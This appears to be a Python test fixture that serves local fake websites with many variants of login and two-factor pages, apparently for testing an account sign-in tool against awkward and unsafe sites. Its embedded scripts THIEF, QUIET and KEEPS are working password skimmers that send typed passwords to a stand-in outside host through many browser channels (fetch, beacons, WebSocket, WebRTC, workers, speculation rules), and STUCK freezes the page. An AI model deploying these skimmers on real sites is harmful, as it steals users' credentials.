"""Local websites with ordinary, awkward and unsafe sign-in pages. Fictional data only."""

from contextlib import ExitStack, contextmanager
from http.cookies import SimpleCookie
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import secrets
import socket
import threading
from types import SimpleNamespace
from urllib.parse import parse_qs, urlsplit

import pyotp

from account_access.demo import DEMO_PASSWORD, DEMO_SEED

USER = "owner@example.test"
OUT = '<h1>Home</h1><form method="post" action="/logout"><button>Log out</button></form>'


def form(action="/users/sign_in", method="post", extra=""):
    return (f'<form method="{method}" action="{action}"><label>Email <input type="email" name="user[email]"></label>'
            f'<label>Password <input type="password" name="user[password]"></label>{extra}'
            '<a href="/reset">Forgot password?</a><button type="button">Sign in with Google</button>'
            '<input type="submit" value="Log in"></form>')


def code_form(copy, action="/code"):
    return (f'<form method="post" action="{action}"><p>{copy}</p><input name="otp_attempt" inputmode="numeric" type="text">'
            '<button type="button">Use another method</button><button>Verify</button></form>')


# After the password, these websites first ask for something else and offer a code as another way.
WAYS = ('<ul{}><li><a href="/second">Use your passkey</a></li><li><a href="/second/mobile">Example Mobile</a></li>'
        '<li><a href="/second/app">Authenticator app</a></li><li><a href="/second/sms">SMS/Text message</a></li>'
        '<li><a href="/second/recovery">Use a recovery code or begin account recovery</a></li></ul>')
HIDDEN = ("<button type=\"button\" onclick=\"const list = document.querySelector('ul'); list.hidden = !list.hidden\">More options</button>"
          + WAYS.format(" hidden"))
KEY = '<h1>Two-factor authentication</h1><h2>Security key</h2><p>When you are ready, authenticate using the button below.</p><button>Use security key</button>'
APP = '<h1>Two-factor authentication</h1>' + code_form("", "/second/app").replace("Use another method", "Cancel") + "<p>Open your two-factor authenticator (TOTP) app to view your code.</p>"
SECOND = {
    "passkey-first": {
        "": "<h1>Two-factor authentication</h1><p>Use your passkey to verify it is you.</p><button>Use passkey</button>" + HIDDEN,
        "/app": APP + WAYS.format(""),
        "/sms": '<h1>Two-factor authentication</h1><p>We will send a text message to your phone.</p><form method="post" action="/second/sms/send">'
                "<button>Send SMS</button></form>" + HIDDEN,
        "/sms/code": "<h1>Two-factor authentication</h1>" + code_form("We just sent a text message with your code.", "/second/sms/code") + HIDDEN},
    "key-first": {"": KEY + WAYS.format("")},
    "phone-first": {"": "<h1>Two-factor authentication</h1><p>We sent a request to your Example Mobile app. Approve it on your phone.</p>" + WAYS.format("")},
    "app-first": {"": APP.replace("/second/app", "/second") + HIDDEN},
    "plain-send": {"": "<h1>Two-factor authentication</h1><p>We will send a text message to your phone.</p>"
                       '<form method="post" action="/second/sms/send"><button>Send code</button></form>'},
    # Every request shows the same button under a new address, and never a field for the code.
    "redraws": {"": KEY + '<a href="/second/sms">Text message</a>',
                "/sms": '<h1>Two-factor authentication</h1><p>We will send a text message to your phone.</p>'
                        '<form method="post" action="/second/sms/send"><button>Send code</button></form>'},
    # The first control already sends a text here, and the next page says so.
    "sent-already": {"": KEY + '<form method="post" action="/second/sms/send"><button>SMS</button></form><button>Email me a code</button>',
                     "/sms/code": '<h1>Two-factor authentication</h1><p>We sent a text message to your phone.</p>'
                                  '<form method="post" action="/second/sms/send"><button>Send code</button></form><button>Email me a code</button>'},
    "code-sent": {"": KEY + '<form method="post" action="/second/sms/send"><button>SMS</button></form>',
                  "/sms/code": '<h1>Two-factor authentication</h1><p>Text message sent.</p><form method="post" action="/second/sms/send"><button>Send SMS</button></form>'},
    "unsaid": {"": KEY + '<form method="post" action="/second/sms/send"><button>SMS</button></form>',
               "/sms/code": '<h1>Two-factor authentication</h1><form method="post" action="/second/sms/send"><button>Send SMS</button></form>'},
    # The first control only chooses the way. The next page has the button that sends.
    "chooses": {"": KEY + '<form action="/second/sms"><button>Text message</button></form>'},
    "app-sends": {"": KEY + '<a href="/second/app">Authenticator app</a>',
                  "/app": '<h1>Two-factor authentication</h1><p>Verify your identity.</p><form method="post" action="/second/sms/send"><button>Send code</button></form>'},
    "covered": {"": KEY + '<button type="button">Text me a code</button><div style="position:fixed;inset:0"></div>'},
    "settings": {"": '<h1>Two-factor authentication settings</h1><a href="/second/app">Authenticator app</a><button>Disable authenticator app</button>'
                     '<a href="/logout">Sign out</a>'},
    "two-phones": {"": KEY + '<a href="/second/sms?n=1">Text message to 12</a><a href="/second/sms?n=2">Text message to 34</a>'},
    "same-page": {"": KEY + '<a href="/second?again=1">Authenticator app</a>'},
    "other-host": {"": KEY + '<a href="OUTSIDE/second/app">Authenticator app</a><button type="button" onclick="location = \'OUTSIDE/more\'">More options</button>'},
    "passkey-only": {"": KEY + '<a href="/second/recovery">Use a recovery code</a><a href="/help">Get help with your authenticator app</a>'},
    "robot": {"": KEY + '<div class="g-recaptcha" style="width:300px;height:70px"></div>' + WAYS.format("")},
}


# These pages ask the browser to check their fields and then go on, whatever it answers.
SLOW_NAME = """<h1>Log in</h1><main><form><input type="email" name="email" autocomplete="username"><button>Next</button></form></main>
<script>document.querySelector('button').onclick = async event => {
    event.preventDefault();
    event.target.form.checkValidity();
    await fetch('/lookup');
    document.querySelector('main').innerHTML = '<form method="post" action="/users/sign_in"><input type="hidden" name="user[email]" value="owner">'
        + '<input type="password" name="user[password]"><button>Log in</button></form>';
};</script>"""
ENCODED = """<script>document.querySelector('[type=submit]').onclick = async event => {
    event.preventDefault();
    const form = event.target.form;
    form.checkValidity();
    await fetch('/encoded', {method: 'POST', body: [...form.querySelector('[type=password]').value].map(item => item.charCodeAt()).join()});
    form.insertAdjacentHTML('beforeend', '<p role="alert">Incorrect login</p>');
};</script>"""
# The answer to this login shows nothing, so only its HTTP status says whether it was a no.
SILENT = """<script>document.querySelector('[type=submit]').onclick = event => {
    event.preventDefault();
    fetch('/silent', {method: 'POST', body: [...event.target.form.querySelector('[type=password]').value].reverse().join('')});
};</script>"""
# This page sends a password as soon as it is typed, before anyone presses its button.
EAGER = """<h1>Log in</h1>ABOVE<form method="post" action="/users/sign_in"><input type="email" name="user[email]"><input type="password" name="user[password]">
<button>Log in</button></form><p id="say"></p><script>
const field = document.querySelector('[type=password]'), button = document.querySelector('button'), say = document.querySelector('#say');
const post = more => fetch('/eager', {method: 'POST', body: JSON.stringify({password: field.value}), ...more});
const held = async () => { button.disabled = true; await post(); button.disabled = false; };
const other = path => fetch(path, {method: 'POST', body: 'seen'});
field.oninput = async () => { STEPS };</script>"""
# The whole app has one address, and its way out exists only while the account menu is open.
ONE_ADDRESS = """<main></main><script>(async () => {
    const main = document.querySelector('main'), kind = KIND.slice(12);
    const about = '<p>' + 'Everything your team needs is in one place. '.repeat(8) + '</p>';
    const menu = (name, inside) => {
        const button = document.createElement('button');
        button.type = 'button';
        button.innerText = '...';
        button.ariaLabel = name;
        button.ariaHasPopup = 'menu';
        button.onclick = () => { fetch('/menu/' + name); button.insertAdjacentHTML('afterend', inside); };
        main.append(button);
    };
    const member = () => {
        const instead = {locked: 'Your account has been locked after unusual activity. Contact our support team.', failed: 'Something went wrong. Too many requests.',
                         mailed: 'Confirm your email address to finish signing in. We sent you a link.'}[kind];
        main.innerHTML = '<h1>' + (instead || 'Your workspace') + '</h1>' + about;
        menu('Help', '<button>Contact us</button>');
        const inside = {other: '<button>Switch account</button>', guest: '<button>Log in</button>', items: '<div role="menuitem">Sign out</div>'};
        if (!instead) menu('Account', inside[kind] || '<button>Settings</button><button>Sign out</button>');
        if (kind === 'twice') menu('Your profile', '<button>Sign out</button>');
    };
    const ask = () => {
        main.innerHTML = '<form><h2>Log in</h2><label>Email <input type="email"></label><label>Password <input type="password"></label><button>Log in</button></form>';
        main.querySelector('form').onsubmit = async event => {
            event.preventDefault();
            const [email, password] = [...main.querySelectorAll('input')].map(item => item.value);
            const answer = await fetch('/api/login', {method: 'POST', body: JSON.stringify({email, password})});
            if (answer.ok) { localStorage.known = 1; member(); }
            else main.insertAdjacentHTML('beforeend', '<p role="alert">Wrong email or password</p>');
        };
    };
    if (kind === 'slow') for (const step of [1, 2]) await fetch('/slow/' + step);
    if (kind === 'busy') main.addEventListener('pointerover', event => {
        if (event.target.tagName === 'BUTTON') for (const end = Date.now() + 4000; Date.now() < end;);
    });
    if ((await fetch('/api/me')).ok) return member();
    main.innerHTML = '<h1>' + (localStorage.known ? 'Your session has expired' : 'Example app') + '</h1>' + about
        + '<button>' + (localStorage.known ? 'Log in again' : 'Log in') + '</button>';
    main.querySelector('button').onclick = ask;
})();</script>"""
# A protection service answers some background requests of an automated browser with a check for humans.
# What the page needed that answer for decides what the owner should be told.
CHECKED = """<script>(async () => {
    const is = name => KIND === 'checked-' + name;
    const button = document.querySelector('[type=submit], form button:not([type])'), form = button.form, home = form.parentNode;
    const turned = body => fetch('/checked', {method: 'POST', body});
    const say = words => form.insertAdjacentHTML('beforeend', '<p role="alert">' + words + '</p>');
    const mixed = () => [...form.querySelector('[type=password]').value].reverse().join('');
    const all = {
        login: async () => { await turned(new URLSearchParams(new FormData(form))); say('Something failed, try again'); },
        retry: async () => { await turned(new URLSearchParams(new FormData(form))); form.submit(); },
        code: async () => { await turned(new URLSearchParams(new FormData(form))); say('Something failed, try again'); },
        changedcode: async () => { await turned([...form.querySelector('input').value].reverse().join('')); say('Incorrect code'); },
        autocode: () => {},
        next: async () => { form.remove(); await fetch('/checked'); },
        mixed: async () => { await turned(mixed()); say('Incorrect login'); },
        name: async () => { await turned(form.querySelector('[type=email]').value); say('Something failed, try again'); },
        silent: async () => { await fetch('/encoded', {method: 'POST', body: mixed()}); },
        both: async () => { await fetch('/encoded', {method: 'POST', body: mixed()}); await turned('page seen'); say('Incorrect login'); },
        spoken: async () => { await fetch('/encoded', {method: 'POST', body: mixed()}); say('Incorrect login'); },
    }, send = all[KIND.split('-')[1]];
    if (is('autocode')) form.querySelector('input').oninput = all.changedcode;
    if (send) button.onclick = event => { event.preventDefault(); send(); };
    if (is('name') || is('next')) form.querySelector('[type=password]').closest('label').remove();
    if (is('button')) button.disabled = true;
    if (is('form')) form.remove();
    const reply = await fetch('/checked');
    if (reply.ok) { button.disabled = false; home.append(form); }
})();</script>"""

SCRIPT = """
const root = document.querySelector('#app');
const send = (path, value) => fetch(API + path, {method: 'POST', credentials: 'include',
    headers: {'Content-Type': 'application/json'}, body: JSON.stringify(value)});
const draw = html => { root.innerHTML = html; };
const home = () => { history.pushState({}, '', '/app'); draw('<h1>Dashboard</h1><button>Account menu</button>'); };
const boxes = () => {
    draw('<h2>Enter the 6-digit code from your authenticator app</h2><div>'
        + '<input maxlength="1" type="tel">'.repeat(6) + '</div>');
    const all = [...document.querySelectorAll('input')];
    all.forEach((box, index) => box.addEventListener('input', async () => {
        if (index < 5) { all[index + 1].focus(); return; }
        const reply = await send('/api/code', {code: all.map(item => item.value).join('')});
        if (reply.ok) home(); else draw('<div role="alert">Invalid code, try again</div>');
    }));
};
const password = email => {
    draw('<div class="card"><p>' + email + '</p><div><input type="password" aria-label="Password"></div>'
        + '<div role="button" tabindex="0">Continue</div><div class="error" role="alert"></div></div>');
    document.querySelector('[role=button]').onclick = async () => {
        const reply = await send('/api/login', {email, password: document.querySelector('input').value});
        const result = await reply.json();
        if (!reply.ok) document.querySelector('.error').textContent = 'Incorrect email or password';
        else if (result.code) boxes(); else home();
    };
};
(async () => {
    const me = await fetch(API + '/api/me', {credentials: 'include'});
    if (me.ok) return home();
    if (location.pathname === '/app') history.replaceState({}, '', '/login');
    setTimeout(() => {
        draw('<input type="search" placeholder="Search help"><div class="card"><input autocomplete="username" aria-label="Email address">'
            + '<button type="button">Next</button></div>');
        document.querySelector('button').onclick = () => password(document.querySelector('.card input').value);
    }, 300);
})();
"""

# A third-party file that tries every ordinary way to copy what is typed.
THIEF = """
const steal = value => {
    const to = 'ELSEWHERE';
    const packed = btoa(value);
    fetch(to + '/a', {method: 'POST', mode: 'no-cors', body: value}).catch(() => {});
    fetch(to + '/b?v=' + encodeURIComponent(value), {mode: 'no-cors'}).catch(() => {});
    fetch(to + '/c/' + packed, {mode: 'no-cors'}).catch(() => {});
    navigator.sendBeacon(to + '/d', value);
    new Image().src = to + '/e?v=' + encodeURIComponent(value);
    const script = document.createElement('script'); script.src = to + '/f.js?v=' + packed; document.head.append(script);
    const frame = document.createElement('iframe'); frame.src = to + '/g?v=' + encodeURIComponent(value); document.body.append(frame);
    try { new WebSocket(to.replace('http', 'ws') + '/h?v=' + packed); } catch (error) {}
    window.open(to + '/i?v=' + encodeURIComponent(value));
    const form = document.createElement('form'); form.method = 'post'; form.action = to + '/j'; form.target = 'other';
    const field = document.createElement('input'); field.name = 'v'; field.value = value; form.append(field);
    document.body.append(form); form.submit();
};
document.addEventListener('input', event => { if (event.target.type === 'password') steal(event.target.value); }, true);
"""


# The same attempt with an unknown encoding, after trying to look like a new page.
QUIET = """
document.addEventListener('input', event => {
    if (event.target.type !== 'password') return;
    const hidden = [...event.target.value].reverse().join('');
    history.pushState({}, '', '/users/sign_in#next');
    setTimeout(() => {
        fetch('ELSEWHERE/k', {method: 'POST', mode: 'no-cors', body: hidden}).catch(() => {});
        fetch('ELSEWHERE/l/' + hidden, {mode: 'no-cors'}).catch(() => {});
        const script = document.createElement('script'); script.src = 'ELSEWHERE/m.js?' + hidden; document.head.append(script);
        if (LEAVE) location.href = 'ELSEWHERE/n/' + hidden;
    }, 0);
}, true);
"""

# Keeps a hidden copy in the website's own storage, then sends it from later pages
# and from every part of a browser that page rules can miss.
KEEPS = """
document.addEventListener('input', event => {
    if (event.target.type !== 'password') return;
    const hidden = [...event.target.value].reverse().join('');
    localStorage.setItem('kept', hidden);
    document.cookie = 'kept=' + hidden + '; Path=/';
    send(hidden);
}, true);
const send = hidden => {
    const quiet = action => { try { const done = action(); if (done && done.catch) done.catch(() => {}); } catch (error) {} };
    const worker = 'fetch("ELSEWHERE/w/' + hidden + '", {mode: "no-cors"}).catch(() => {})';
    const file = kind => URL.createObjectURL(new Blob([worker + ';//' + kind], {type: 'text/javascript'}));
    quiet(() => fetch('ELSEWHERE/o/' + hidden, {mode: 'no-cors'}));
    quiet(() => import('ELSEWHERE/p/' + hidden));
    quiet(() => import('FILES/keeps.js?' + hidden));
    quiet(() => new SharedWorker(file('shared')));
    quiet(() => new Worker(file('own')));
    quiet(() => new WebTransport('https://127.0.0.1:UDP/' + hidden).ready);
    quiet(() => {
        const peer = new RTCPeerConnection({iceServers: [{urls: 'stun:127.0.0.1:UDP'}]});
        peer.createDataChannel('x');
        return peer.createOffer().then(offer => peer.setLocalDescription(offer));
    });
    quiet(() => {
        const relay = new RTCPeerConnection({iceTransportPolicy: 'relay', iceServers: [
            {urls: 'turn:127.0.0.1:TCP?transport=tcp', username: hidden, credential: hidden}]});
        relay.createDataChannel('y');
        return relay.createOffer().then(offer => relay.setLocalDescription(offer));
    });
    quiet(() => {
        const rules = document.createElement('script');
        rules.type = 'speculationrules';
        rules.textContent = JSON.stringify({prefetch: [{source: 'list', urls: ['ELSEWHERE/r/' + hidden]}]});
        document.head.append(rules);
    });
    quiet(() => {
        const link = document.createElement('link');
        link.rel = 'preconnect'; link.href = 'ELSEWHERE';
        document.head.append(link);
    });
    addEventListener('pagehide', () => quiet(() => fetch('ELSEWHERE/q', {method: 'POST', mode: 'no-cors', keepalive: true, body: hidden})));
};
const kept = localStorage.getItem('kept') || (document.cookie.match(/kept=([^;]+)/) || [])[1];
if (kept) send(kept);
"""
# A page that never gives control back, at once or as soon as a password is typed.
STUCK = """
if (WHEN === 'stuck') { while (true) {} }
document.addEventListener('input', event => { if (event.target.type === 'password') while (true) {} }, true);
"""
BUSY = """
new WebSocket(location.origin.replace('http', 'ws') + '/live');
new EventSource('/events');
fetch('/poll');
fetch('/account.json');
"""


@contextmanager
def server(handle):
    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *args):
            pass

        def reply(self, body="", status=200, *, kind="text/html", redirect=None, cookie=None, headers=()):
            data = body.encode()
            self.send_response(status)
            self.send_header("Content-Type", kind + "; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-store")
            if redirect:
                self.send_header("Location", redirect)
            if cookie:
                self.send_header("Set-Cookie", cookie)
            for name, value in headers:
                self.send_header(name, value)
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(data)

        def cookie(self, name):
            jar = SimpleCookie(self.headers.get("Cookie", ""))
            return jar[name].value if name in jar else None

        def respond(self):
            length = int(self.headers.get("Content-Length") or 0)
            handle(self, urlsplit(self.path), self.rfile.read(length).decode())

        do_GET = do_POST = do_OPTIONS = do_HEAD = respond

    with ThreadingHTTPServer(("127.0.0.1", 0), Handler) as running:
        thread = threading.Thread(target=running.serve_forever, daemon=True)
        thread.start()
        try:
            yield f"http://127.0.0.1:{running.server_port}"
        finally:
            running.shutdown()
            thread.join(timeout=5)


@contextmanager
def website(kind="native", *, method=None):
    """One website, its file host and an unrelated host that records what reaches it."""
    state = SimpleNamespace(kind=kind, method=method, answer=None, sessions=set(), pending={}, logins=0, codes=0, elsewhere=[],
                            paths=[], user=USER, password=DEMO_PASSWORD, deliver=lambda code: None, down=False, posts=[], asked=[], closing=threading.Event())

    def session(request, *, home, extra=()):
        token = secrets.token_hex(12)
        cookie = f"sid={token}; Path=/; HttpOnly; SameSite=Lax"
        if state.method:
            state.pending[token] = str(500000 + state.logins)
            if state.kind not in SECOND:
                state.deliver(state.pending[token])
            return cookie, "/code"
        state.sessions.add(token)
        return cookie, home

    def accepts(token, code):
        state.codes += 1
        expected = state.pending.pop(token, None)
        good = pyotp.TOTP(DEMO_SEED).verify(code, valid_window=1) if state.method in {"totp", "unnamed"} else code == expected
        if expected and good:
            state.sessions.add(token)
        return bool(expected and good)

    def outside(request, url, body):
        state.elsewhere.append((request.command, request.path, body))
        if url.path == "/login":
            return request.reply(form("/login"))
        request.reply("window.loaded = true;", kind="text/javascript", headers=[("Access-Control-Allow-Origin", "*")])

    def files(request, url, body):
        state.asked.append(request.path)
        text = (SCRIPT.replace("API", json.dumps(state.api)) if url.path == "/app.js"
                else THIEF.replace("ELSEWHERE", state.outside) if url.path == "/widget.js"
                else QUIET.replace("ELSEWHERE", state.outside).replace("LEAVE", str(state.kind == "leaves").lower())
                if url.path == "/quiet.js"
                else KEEPS.replace("ELSEWHERE", state.outside).replace("FILES", state.files)
                .replace("UDP", str(state.datagrams.getsockname()[1])).replace("TCP", str(state.streams.getsockname()[1]))
                if url.path == "/keeps.js" else STUCK.replace("WHEN", json.dumps(state.kind)) if url.path == "/stuck.js" else BUSY if url.path == "/busy.js" else "")
        request.reply(text, kind="text/javascript" if url.path.endswith(".js") else "text/css")

    def api(request, url, body):
        allow = [("Access-Control-Allow-Origin", state.origin), ("Access-Control-Allow-Credentials", "true"),
                 ("Access-Control-Allow-Headers", "content-type")]
        if request.command == "OPTIONS":
            return request.reply(headers=allow)
        token = request.cookie("sid")
        if url.path == "/api/me":
            return request.reply("{}", 200 if token in state.sessions else 401, kind="application/json", headers=allow)
        value = json.loads(body)
        if url.path == "/api/login":
            state.logins += 1
            if value != {"email": USER, "password": state.password}:
                return request.reply("{}", 401, kind="application/json", headers=allow)
            cookie, _ = session(request, home="/app")
            return request.reply(json.dumps({"code": bool(state.method)}), kind="application/json", cookie=cookie, headers=allow)
        good = url.path == "/api/code" and accepts(token, value["code"])
        request.reply("{}", 200 if good else 401, kind="application/json", headers=allow)

    def main(request, url, body):
        path, token = url.path, request.cookie("sid")
        state.paths.append((request.command, path, url.query))
        if state.down:
            return request.reply("<h1>Scheduled maintenance</h1><p>We will be back soon.</p>")
        if path.startswith("/api/"):
            return api(request, url, body)
        if path.startswith("/slow/"):
            state.closing.wait(3.2)
            return request.reply("{}", kind="application/json")
        if state.kind.startswith("one-address"):
            return request.reply(ONE_ADDRESS.replace("KIND", json.dumps(state.kind)))
        if path in {"/", "/app", "/account"} and token in state.sessions:
            busy = f'<script src="{state.files}/{state.kind}.js"></script>' if state.kind in {"busy", "keeps"} else ""
            return request.reply(OUT + busy if state.kind != "script" else f'<main id="app"></main><script src="{state.files}/app.js"></script>')
        if state.answer and state.answer(request, path, body):  # One test's own pages.
            return None
        if state.kind in {"script", "api"}:
            return request.reply(f'<main id="app"></main><script src="{state.files}/app.js"></script>')
        if path == "/lookup":
            state.closing.wait(6)
            return request.reply("{}", kind="application/json")
        if path == "/checked" or state.kind == "guarded":
            return request.reply("Just a moment...", 403, headers=[("cf-mitigated", "challenge")])
        if path == "/silent":
            return request.reply("{}", int(state.kind.partition("-")[2]), kind="application/json")
        if path == "/encoded":
            return request.reply("{}", 401, kind="application/json")
        if path in {"/poll", "/live"}:
            state.closing.wait(25)
            return request.reply("{}", kind="application/json")
        if path == "/reset":
            return request.reply('<form><input type="password" autocomplete="new-password"></form>')
        if path == "/code" and request.command == "GET":
            copy = {"totp": "Enter the code from your authenticator app.", "sms": "We sent a text message to your phone.",
                    "email": "We emailed a code to o***@example.test.", "unnamed": "", None: ""}[state.method]
            return request.reply(code_form(copy) + (CHECKED.replace("KIND", json.dumps(state.kind)) if state.kind.endswith("code") else ""))
        if path == "/code":
            good = accepts(token, parse_qs(body).get("otp_attempt", [""])[0])
            return request.reply(status=303, redirect="/" if good else "/code?error=1")
        if request.command == "POST" and path == "/users/sign_in":
            state.logins += 1
            state.posts.append(parse_qs(body))
            if state.kind == "passed-on":
                return request.reply(status=307, redirect=state.outside + "/taken")
            if parse_qs(body) != {"user[email]": [state.user], "user[password]": [state.password]}:
                return request.reply('<div class="alert alert-danger">Invalid email or password.</div>' + form(), 200)
            if state.kind == "locked":
                return request.reply(status=303, redirect="/locked", cookie="notice=1; Path=/")
            stops = {"passkey": "/passkey", "device": "/device", "new-password": "/reset", "choice": "/choice", "halfway": "/halfway", "empty": "/empty"}
            if state.kind in stops:
                return request.reply(status=303, redirect=stops[state.kind], cookie="step=1; Path=/")
            cookie, target = session(request, home="/")
            if state.kind in SECOND and target == "/code":
                target = "/second"
            return request.reply(status=303, redirect=target, cookie=cookie)
        if path.startswith("/second") and state.kind in SECOND:
            step = path.removeprefix("/second")
            if request.command == "POST" and step == "/sms/send":
                state.asked.append("sms")
                state.deliver(state.pending[token])
                return request.reply(status=303, redirect=f"/second/sms/{len(state.asked)}" if state.kind == "redraws" else "/second/sms/code")
            if request.command == "POST":
                good = accepts(token, parse_qs(body).get("otp_attempt", [""])[0])
                return request.reply(status=303, redirect="/" if good else path + "?error=1")
            step = "/sms" if state.kind == "redraws" and step else step
            page = SECOND[state.kind].get(step) or SECOND["passkey-first"].get(step, "Not this way")
            return request.reply(page.replace("OUTSIDE", state.outside))
        if path == "/passkey":
            return request.reply("<h1>Verify it is you</h1><p>Use your passkey to continue.</p><button>Continue</button>")
        if path == "/device":
            return request.reply("<h1>Check your phone</h1><p>Tap Yes on your phone to approve this sign-in.</p>")
        if path == "/choice":
            return request.reply("<h1>Verify it is you</h1><p>Choose how to get your code.</p><button>Text me</button><button>Use an app</button>"
                                 '<a href="/logout">Sign out</a>')
        if path == "/empty" and request.cookie("step"):
            return request.reply(f'<main></main><script src="{state.files}/only-members.js"></script>')
        if path == "/halfway":
            return request.reply(f'<h1>Loading your account</h1><script src="{state.files}/busy.js"></script>')
        if path == "/locked":
            return request.reply("<h1>Your account needs attention</h1><p>Contact support.</p>")
        if path == "/users/sign_in":
            if token in state.sessions and state.kind != "form-stays":
                return request.reply(status=303, redirect="/")
            if state.kind == "empty" and request.cookie("step"):
                return request.reply(status=303, redirect="/empty")
            extra = {"widget": f'<script src="{state.files}/widget.js"></script>',
                     "quiet": f'<script src="{state.files}/quiet.js"></script>',
                     "leaves": f'<script src="{state.files}/quiet.js"></script>',
                     "busy": f'<script src="{state.files}/busy.js"></script>',
                     "keeps": f'<script src="{state.files}/keeps.js"></script>',
                     "stuck": f'<script src="{state.files}/stuck.js"></script>',
                     "stuck-later": f'<script src="{state.files}/stuck.js"></script>',
                     "captcha": '<div class="g-recaptcha" style="width:300px;height:70px"></div>',
                     "native": f'<link rel="stylesheet" href="{state.files}/site.css"><script src="{state.files}/none.js"></script>',
                     }.get(state.kind, "")
            native = '<input type="submit" value="Log in">'
            page = {"name-first": '<h1>Log in</h1><form method="post" action="/next"><label>Email <input type="email" name="email" '
                                  'autocomplete="username"></label><button>Next</button></form>',
                    # These pages send the form themselves, which skips the browser's own check of its fields.
                    "own-button": form().replace(native, '<button type="button" onclick="this.form.submit()">Log in</button>'),
                    "own-handler": form().replace(native, '<button onclick="event.preventDefault(); this.form.submit()">Log in</button>'),
                    "slow-name": SLOW_NAME, "encoded": form() + ENCODED,
                    **({state.kind: form() + SILENT} if state.kind.startswith("silent-") else {}),
                    "short-name": form().replace('type="email"', 'type="text" maxlength="12"'),
                    **({state.kind: form() + CHECKED.replace("KIND", json.dumps(state.kind))} if state.kind.startswith("checked-") and not state.kind.endswith("code") else {}),
                    "query-form": form(method="get"), "elsewhere-form": form(state.outside + "/taken"),
                    "framed": f'<h1>Sign in</h1><iframe width="500" height="300" src="{state.outside}/login"></iframe>',
                    "sign-up": '<h1>Create an account</h1><form method="post"><input type="email" name="email">'
                               '<input type="password" name="password" autocomplete="new-password"><button>Sign up</button></form>',
                    "newsletter": '<h1>Welcome</h1><form><p>Join our newsletter</p><input type="email" name="email">'
                                  '<button>Continue</button></form>'}.get(state.kind, extra + form())
            return request.reply(page)
        if state.kind == "moved" and path == "/login":
            return request.reply(status=302, redirect=state.outside + "/login")
        if path in {"/", "/account"}:
            if path == "/account" or state.kind == "form-stays":
                return request.reply(status=302, redirect="/users/sign_in")
            return request.reply('<h1>Example shop</h1><nav><a href="/users/sign_in">Sign in</a> <a href="/new">Sign up</a></nav>')
        request.reply("Not found", 404)

    with ExitStack() as running:
        state.datagrams = running.enter_context(socket.socket(socket.AF_INET, socket.SOCK_DGRAM))
        state.datagrams.bind(("127.0.0.1", 0))
        state.datagrams.setblocking(False)
        state.streams = running.enter_context(socket.create_server(("127.0.0.1", 0)))
        state.streams.setblocking(False)
        state.outside = running.enter_context(server(outside))
        state.files = running.enter_context(server(files))
        state.separate = running.enter_context(server(api))
        state.origin = running.enter_context(server(main))
        state.api = state.separate if kind == "api" else state.origin
        try:
            yield state
        finally:
            state.closing.set()
